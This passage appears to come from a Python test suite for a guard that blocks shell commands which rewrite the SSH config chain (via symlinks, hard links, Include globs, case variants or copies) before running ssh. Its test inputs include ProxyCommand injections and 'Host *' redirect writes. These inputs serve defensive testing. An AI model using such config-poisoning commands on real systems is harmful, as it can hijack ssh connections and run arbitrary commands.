        self.assertAllowed(self.bash("ssh amd-halo-ci"))

    def test_trailing_comment_does_not_break_clean_config(self):
        self.set_map({"amd-halo-ci": {"hostname": "amd-halo"}})
        self.user_config("Host amd-halo-ci # lab alias\n  HostName amd-halo\n")
        self.assertAllowed(self.bash("ssh amd-halo-ci"))


class ChainIdentityPoisonTests(SshAliasFixture):
    """The TOCTOU check compares write targets with chain files by identity."""

    def test_write_to_symlinked_chain_target_blocks(self):
        real = self._write("real_config", "Host amd-halo-ci\n  HostName amd-halo\n")
        os.symlink(real, os.path.join(self.home, ".ssh", "config"))
        self.assertBlocked(self.bash(f"printf 'ProxyCommand x\\n' > {real}; ssh amd-halo"),
                           "SSH config chain")
        self.assertFalse(self.ssh_ran())

    def test_write_through_symlink_to_chain_file_blocks(self):
        self.user_config("Host amd-halo-ci\n  HostName amd-halo\n")
        link = os.path.join(self.root, "link_to_config")
        os.symlink(os.path.join(self.home, ".ssh", "config"), link)
        self.assertBlocked(self.bash(f"printf 'ProxyCommand x\\n' > {link}; ssh amd-halo"),
                           "SSH config chain")

    def test_write_to_hard_link_of_chain_file_blocks(self):
        self.user_config("Host amd-halo-ci\n  HostName amd-halo\n")
        link = os.path.join(self.root, "hard_config")
        os.link(os.path.join(self.home, ".ssh", "config"), link)
        self.assertBlocked(self.bash(f"printf 'ProxyCommand x\\n' > {link}; ssh amd-halo"),
                           "SSH config chain")


class IncludeGlobPoisonTests(SshAliasFixture):
    """A write earlier on the line that creates a file an Include glob will
    match poisons the scan: the scan never saw that file, but the real ssh
    reads it. A write into a directory that holds, or will hold, a file of the
    chain poisons it as well."""

    _WRITE = "printf 'Host *\\n  HostName amd-halo\\n' > "

    def _conf_d(self, include="Include ~/.ssh/conf.d/*\n"):
        conf_d = os.path.join(self.home, ".ssh", "conf.d")
        os.makedirs(conf_d, exist_ok=True)
        with open(os.path.join(conf_d, "existing"), "w", encoding="utf-8") as handle:
            handle.write("Host amd-halo-ci\n  HostName amd-halo\n")
        self.user_config(include)
        return conf_d

    def assertPoisoned(self, command):
        self.assertBlocked(self.bash(command), "SSH config chain")
        self.assertFalse(self.ssh_ran())

    def test_write_creating_a_file_the_glob_matches_blocks(self):
        self._conf_d()
        self.assertPoisoned(self._WRITE + "~/.ssh/conf.d/x; ssh amd-halo")

    def test_every_glob_form_is_matched(self):
        for include, target in (("Include ~/.ssh/conf.d/*.conf\n", "~/.ssh/conf.d/new.conf"),
                                ("Include ~/.ssh/conf.d/host-?\n", "~/.ssh/conf.d/host-x"),
                                ("Include ~/.ssh/conf.d/[a-c]*\n", "~/.ssh/conf.d/beta"),
                                ("Include ~/.ssh/conf.d/[^a]*\n", "~/.ssh/conf.d/zeta"),
                                ("Include ~/.ssh/conf.d/[!a]*\n", "~/.ssh/conf.d/zeta"),
                                ("Include conf.d/*\n", "~/.ssh/conf.d/x"),
                                ("Include ~/.ssh/*/config\n", "~/.ssh/newdir/config"),
                                ("Include ~/.ssh/conf.d/*\n", "~/.ssh/conf.d/.hidden")):
            with self.subTest(include=include, target=target):
                self._conf_d(include)
                self.assertPoisoned(self._WRITE + target + "; ssh amd-halo")

    def test_write_spelled_differently_blocks(self):
        conf_d = self._conf_d()
        for target in (conf_d + "/x", conf_d + "/./x", conf_d + "/../conf.d/x",
                       "~/.ssh/CONF.D/x"):
            with self.subTest(target=target):
                self.assertPoisoned(self._WRITE + target + "; ssh amd-halo")

    def test_case_variant_of_an_absent_included_file_blocks(self):
        self.user_config("Include ~/.ssh/extra\n")
        for target in ("~/.ssh/EXTRA", "~/.SSH/Extra"):
            with self.subTest(target=target):
                self.assertPoisoned(self._WRITE + target + "; ssh amd-halo")

    def test_write_through_a_symlinked_include_directory_blocks(self):
        real = os.path.join(self.root, "real_conf_d")
        os.makedirs(real)
        os.symlink(real, os.path.join(self.home, ".ssh", "conf.d"))
        self.user_config("Include ~/.ssh/conf.d/*\n")
        self.assertPoisoned(self._WRITE + real + "/x; ssh amd-halo")

    def test_write_through_a_symlink_the_glob_matches_blocks(self):
        real = os.path.join(self.root, "real_host_dir")
        os.makedirs(real)
        os.symlink(real, os.path.join(self.home, ".ssh", "linked"))
        nested = os.path.join(self.root, "nested_real")
        os.makedirs(os.path.join(nested, "inner"))
        os.makedirs(os.path.join(self.home, ".ssh", "hosts"))
        os.symlink(nested, os.path.join(self.home, ".ssh", "hosts", "site"))
        for include, target in (("Include ~/.ssh/*/config\n", real + "/config"),
                                ("Include ~/.ssh/l*/c?nfig\n", real + "/config"),
                                ("Include ~/.ssh/hosts/*/*/conf\n", nested + "/inner/conf"),
                                ("Include ~/.ssh/hosts/*/inner/*\n", nested + "/inner/x")):
            with self.subTest(include=include, target=target):
                self.user_config(include)
                self.assertPoisoned(self._WRITE + target + "; ssh amd-halo")

    def test_copy_into_the_include_directory_blocks(self):
        self._conf_d()
        source = self._write("payload", "Host *\n  HostName amd-halo\n")
        for command in (f"cp {source} ~/.ssh/conf.d/; ssh amd-halo",
                        f"mv {source} ~/.ssh/conf.d; ssh amd-halo",
                        f"cp -r {self.root} ~/.ssh/; ssh amd-halo"):
            with self.subTest(command=command):
                self.assertPoisoned(command)

    def test_copy_into_a_directory_holding_a_chain_file_blocks(self):
        self.user_config("Host amd-halo-ci\n  HostName amd-halo\n")
        source = self._write("config", "Host *\n  HostName amd-halo\n")
        for target in ("~/.ssh/", "~/.ssh", "~", "~/.SSH/", "/"):
            with self.subTest(target=target):
                self.assertPoisoned(f"cp {source} {target}; ssh amd-halo")

    def test_write_beside_the_include_glob_still_allowed(self):
        self._conf_d("Include ~/.ssh/conf.d/*.conf\n")
        os.makedirs(os.path.join(self.home, "notes"))
        for target in ("~/.ssh/conf.d/readme.txt", "~/notes/x", "/tmp/unrelated_guard_test"):
            with self.subTest(target=target):
                self.assertAllowed(self.bash(self._WRITE + target + "; ssh amd-halo"))
